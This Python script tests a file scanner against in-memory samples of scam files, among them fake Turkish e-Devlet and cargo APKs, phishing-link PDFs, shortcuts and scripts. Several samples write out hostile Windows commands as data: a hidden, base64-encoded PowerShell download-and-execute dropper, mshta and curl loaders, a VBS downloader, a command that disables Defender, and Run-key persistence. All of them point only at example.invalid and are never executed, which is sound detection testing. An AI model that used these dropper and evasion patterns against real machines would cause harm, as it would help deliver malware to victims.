"""Check the file scanner on harmless copies of common scam files.

Builds each sample in memory (a fake e-Devlet app, a cargo app that reads SMS, PDFs
with links, a web page) and prints the verdict the file scanner gives it. Nothing
harmful is made: the apps hold no code and the links are never opened. The listed
link is Google's own test page, which Web Risk reports as phishing on purpose.
Windows shortcuts and scripts are written here too; their commands only name
example.invalid, a name that can never exist, and nothing is executed.
Run it in the worker, which holds the Web Risk key:
    dc exec -T worker python scripts/file_samples.py
"""
import io
import logging
import os
import struct
import sys
import zipfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

GOOGLE_TEST_PHISHING = 'http://testsafebrowsing.appspot.com/s/phishing.html'


def axml(package, permissions):
    """A minimal binary AndroidManifest.xml (UTF-16 string pool)."""
    strings = ['manifest', 'package', package, 'uses-permission', 'name'] + permissions
    index = {s: i for i, s in enumerate(strings)}
    body = b''.join(struct.pack('<H', len(s)) + s.encode('utf-16-le') + b'\0\0' for s in strings)
    offsets, at = [], 0
    for s in strings:
        offsets.append(at)
        at += 2 + len(s) * 2 + 2
    body += b'\0' * (-len(body) % 4)
    pool_header = 28 + 4 * len(strings)
    pool = struct.pack('<HHIIIIII', 0x0001, 28, pool_header + len(body), len(strings), 0, 0, pool_header, 0)
    pool += b''.join(struct.pack('<I', o) for o in offsets) + body

    def element(tag, attributes):
        attrs = b''.join(struct.pack('<IIIHBBI', 0xFFFFFFFF, index[n], index[v], 8, 0, 3, index[v]) for n, v in attributes)
        return struct.pack('<HHIIIIIHHHHHH', 0x0102, 16, 36 + len(attrs), 1, 0xFFFFFFFF, 0xFFFFFFFF, index[tag], 20, 20, len(attributes), 0, 0, 0) + attrs

    document = pool + element('manifest', [('package', package)]) + b''.join(element('uses-permission', [('name', p)]) for p in permissions)
    return struct.pack('<HHI', 0x0003, 8, 8 + len(document)) + document


def apk(package, permissions):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, 'w') as archive:
        archive.writestr('AndroidManifest.xml', axml(package, permissions))
        archive.writestr('classes.dex', b'dex\n035\0')
    return stream.getvalue()


def pdf_with_link(url):
    from pypdf import PdfWriter
    from pypdf.annotations import Link
    writer = PdfWriter()
    writer.add_blank_page(200, 200)
    writer.add_annotation(page_number=0, annotation=Link(rect=(10, 10, 100, 50), url=url))
    stream = io.BytesIO()
    writer.write(stream)
    return stream.getvalue()


def zipped(files):
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, 'w', zipfile.ZIP_DEFLATED) as archive:
        for name, data in files:
            archive.writestr(name, data)
    return stream.getvalue()


def rar(name, data):
    """A RAR 4 archive holding one stored file."""
    import zlib

    def header(kind, flags, body=b''):
        raw = struct.pack('<BHH', kind, flags, 7 + len(body)) + body
        return struct.pack('<H', zlib.crc32(raw) & 0xffff) + raw
    encoded = name.encode()
    body = struct.pack('<IIBIIBBHI', len(data), len(data), 3, zlib.crc32(data), 0, 20, 0x30, len(encoded), 0) + encoded
    return b'Rar!\x1a\x07\x00' + header(0x73, 0, b'\0' * 6) + header(0x74, 0x8000, body) + data + header(0x7b, 0)


def shortcut(target, arguments='', icon='', show=1):
    """A Windows shortcut (MS-SHLLINK) to target with Unicode string data; it is never run."""
    flags = 0x02 | 0x80 | (0x20 if arguments else 0) | (0x40 if icon else 0)
    header = b'L\0\0\0' + bytes.fromhex('0114020000000000c000000000000046') + struct.pack('<II', flags, 0x20)
    header += b'\0' * 24 + struct.pack('<IIII', 0, 0, show, 0) + b'\0' * 8
    base = target.encode('cp1252') + b'\0'
    volume = struct.pack('<IIII', 16, 3, 0x1234, 0) + b'\0'  # fixed drive, empty label
    info_header = 0x1C
    volume_at, base_at = info_header, info_header + len(volume)
    suffix_at = base_at + len(base)
    body = volume + base + b'\0'
    info = struct.pack('<IIIIIII', info_header + len(body), info_header, 1, volume_at, base_at, 0, suffix_at) + body
    strings = b''.join(struct.pack('<H', len(text)) + text.encode('utf-16-le') for text in (arguments, icon) if text)
    return header + info + strings


def script(text, encoding='utf-8'):
    return text.encode(encoding)


def samples():
    """(file name, bytes, expected verdicts)"""
    accessibility = 'android.permission.BIND_ACCESSIBILITY_SERVICE'
    return [
        ('e-Devlet.apk', apk('com.edevlet.giris', [accessibility, 'android.permission.INTERNET']), {'high_risk'}),  # fake package + takeover
        ('Kargo Takip.apk', apk('com.ptt.kargotakip', ['android.permission.RECEIVE_SMS']), {'suspicious'}),
        ('notes.apk', apk('org.example.notes', ['android.permission.INTERNET']), {'not_found', 'unknown'}),
        ('Fatura.pdf', pdf_with_link('https://garanti-bbva-giris.xyz/login'), {'suspicious', 'malicious'}),
        ('Odeme.pdf', pdf_with_link(GOOGLE_TEST_PHISHING), {'malicious'}),
        ('Brosur.pdf', pdf_with_link('https://www.garantibbva.com.tr/'), {'not_found', 'unknown'}),
        ('Kargo.rar', rar('Kargo Takip.apk', apk('com.ptt.kargotakip', ['android.permission.RECEIVE_SMS'])), {'suspicious'}),
        ('Fatura.zip', zipped([('Fatura.pdf.exe', b'MZ' + b'\0' * 64)]), {'suspicious', 'malicious'}),
        ('photos.zip', zipped([('tatil/deniz.jpg', b'\xff\xd8\xff\xe0'), ('tatil/notlar.txt', b'merhaba')]), {'not_found', 'unknown'}),
        ('odeme.html', f'<html><body><a href="{GOOGLE_TEST_PHISHING}">Öde</a></body></html>'.encode(), {'malicious'}),
    ] + shortcut_and_script_samples()


def shortcut_and_script_samples():
    """Shortcuts and scripts written here: the commands only name example.invalid and are never run."""
    import base64
    powershell = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    dropper = 'IEX (New-Object Net.WebClient).DownloadString("http://example.invalid/a.ps1")'
    encoded = base64.b64encode(dropper.encode('utf-16-le')).decode()
    risky, clean = {'suspicious', 'high_risk', 'malicious'}, {'not_found', 'unknown'}
    return [
        ('Fatura.pdf.lnk', shortcut(powershell, '-nop -w hidden -enc ' + encoded, r'C:\Windows\System32\imageres.dll,2'), risky),
        ('Kargo.lnk', shortcut(r'C:\Windows\System32\mshta.exe', ' ' * 260 + 'http://example.invalid/k.hta'), risky),
        ('e-Devlet.lnk', shortcut(r'C:\Windows\System32\cmd.exe', '/c curl -o %TEMP%\\a.exe http://example.invalid/a.exe & start %TEMP%\\a.exe'), risky),
        ('Firefox.lnk', shortcut(r'C:\Program Files\Mozilla Firefox\firefox.exe'), clean),
        ('Belgeler.lnk', shortcut(r'C:\Users\Public\Documents'), clean),
        ('odeme.vbs', script('Set s = CreateObject("WScript.Shell")\r\nSet x = CreateObject("MSXML2.XMLHTTP")\r\n'
                             'x.Open "GET", "http://example.invalid/p.exe", False\r\ns.Run "p.exe", 0, False\r\n'), risky),
        ('fatura.js', script('var a=String.fromCharCode(87,83);var b=String.fromCharCode(99,114);var c=String.fromCharCode(105);'
                             'eval(a+b+c);'), risky),
        ('kur.bat', script('@echo off\r\npowershell -NoProfile -EncodedCommand ' + encoded + '\r\n'), risky),
        ('guncelle.ps1', script('Set-MpPreference -DisableRealtimeMonitoring $true\r\n'
                                'Invoke-WebRequest http://example.invalid/u.exe -OutFile $env:TEMP\\u.exe\r\n', 'utf-16'), risky),
        ('baslat.cmd', script(r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v u /d C:\u.exe /f'), risky),
        ('backup.bat', script('@echo off\r\nxcopy "%USERPROFILE%\\Documents" D:\\Yedek /E /Y\r\necho Tamam\r\n'), clean),
        ('temizle.ps1', script('Get-ChildItem $env:TEMP -Recurse | Remove-Item -Force -ErrorAction SilentlyContinue\r\nWrite-Host "Bitti"', 'utf-16'), clean),
        ('menu.js', script('document.querySelector("#menu").addEventListener("click", function () { this.classList.toggle("open"); });'), clean),
        ('yardim.ps1', script('# Yardım: https://learn.microsoft.com/powershell\r\nGet-Date\r\nGet-Process | Sort-Object CPU | Select-Object -First 5'), clean),
        ('Rapor.docx', docx('Aylık rapor', 'https://www.tcmb.gov.tr/'), clean),
        ('notlar.txt', script('Toplantı notları\r\nYarın 10:00 https://www.example.com/takvim\r\n'), clean),
    ]


def docx(text, link):
    """A minimal Word document with one paragraph and one link, without macros."""
    rels = ('<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
            '</Relationships>')
    doc_rels = ('<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                f'<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="{link}" TargetMode="External"/>'
                '</Relationships>')
    types = ('<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
             '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
             '<Default Extension="xml" ContentType="application/xml"/>'
             '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>')
    body = ('<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body><w:p><w:hyperlink r:id="rId9"><w:r><w:t>'
            f'{text}</w:t></w:r></w:hyperlink></w:p></w:body></w:document>')
    return zipped([('[Content_Types].xml', types), ('_rels/.rels', rels), ('word/document.xml', body), ('word/_rels/document.xml.rels', doc_rels)])


def main():
    logging.disable(logging.ERROR)
    from services.file_deep_analyzer import FileDeepAnalyzer
    analyzer, passed = FileDeepAnalyzer(), 0
    cases = samples()
    for name, content, expected in cases:
        report = analyzer.comprehensive_analysis(content, name)
        links = report.get('link_check') or {}
        ok = report['verdict'] in expected
        passed += ok
        print(f"{'PASS' if ok else 'FAIL'}  {name:<16} {report['verdict']:<11} links={links.get('status', '-')}"
              f" listed={[x['host'] for x in links.get('listed', [])]} look-alike={[x['brand'] for x in links.get('lookalikes', [])]}")
    print(f'\n{passed} of {len(cases)} as expected')
    return 0 if passed == len(cases) else 1


if __name__ == '__main__':
    sys.exit(main())
